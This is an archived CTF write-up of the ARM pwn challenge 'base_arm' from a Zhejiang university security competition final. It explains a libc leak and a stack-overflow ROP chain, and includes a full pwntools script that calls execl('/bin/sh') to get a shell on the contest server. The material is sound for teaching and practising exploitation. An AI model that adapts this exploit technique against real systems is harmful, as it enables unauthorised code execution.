---
title: 第九届浙江省大学生网络与信息安全竞赛 决赛 - base_arm
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2026/11/16/base_arm.final
published_at: '2026-11-16'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- ROP
- arm
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:5e6b9a168ae632453da51d4036c00c9b885ce458b0cd3f1ab6dd23bc1fd7bd0a
---

> **原文标题**：第九届浙江省大学生网络与信息安全竞赛 决赛 - base_arm
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2026/11/16/base_arm.final>
> **发布日期**：2026-11-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件属性

| 属性 | 值 |
| --- | --- |
| Arch | armhf |
| RELRO | Full |
| Canary | off |
| NX | on |
| PIE | off |
| strip | no |
| libc | 2.35-0ubuntu1 |

## 解题思路

题目上来送了 libc，还给了一个非常直接的栈溢出，直接找 gadget 就行。
简单一点可以设置完 `r0` 直接运行 `system`，我这里运行
`execl("/bin/sh", "/bin/sh", NULL)` 是差不多的。

找的 gadget 里面不能有 `pop {..., sp, ...}` 之类涉及 sp 寄存器的指令，会报
SIGILL 异常。

## EXPLOIT

```iseeu
from pwn import *
def GOLD_TEXT(x): return f'\x1b[33m{x}\x1b[0m'
context.arch = 'arm'
EXE = './base_arm'

def payload(lo: int):
    global t
    if lo:
        if lo & 2:
            t = process(['qemu-arm', '-g', '1337', EXE])
            gdb.attach(('127.0.0.1', 1337), 'b *0x10560\nc', EXE)
        else:
            t = process(['qemu-arm', EXE])
    else:
        t = remote('10.1.100.107', 9999)
    elf = ELF(EXE)
    libc = ELF('libc.so.6')

    t.recvuntil(b'stream:')
    stdout = int(t.recvline(), 16)
    libc_base = stdout - libc.symbols['_IO_2_1_stdout_']
    success(GOLD_TEXT(f'Leak libc_base: {libc_base:#x}'))
    libc.address = libc_base

    t.sendafter(b'message: ', flat({ 0x44: [
        libc_base + 0xbd3a0, # pop {r2, sl, ip, pc}
        0,
        0,
        0,
        libc_base + 0x843b8, # pop {r0, r1, pc}
        next(libc.search(b'/bin/sh')),
        next(libc.search(b'/bin/sh')),
        libc.symbols['execl'],
    ]}, filler=b'\0'))

    t.clean()
    t.interactive()
    t.close()
```

![flag](./images/01.webp)
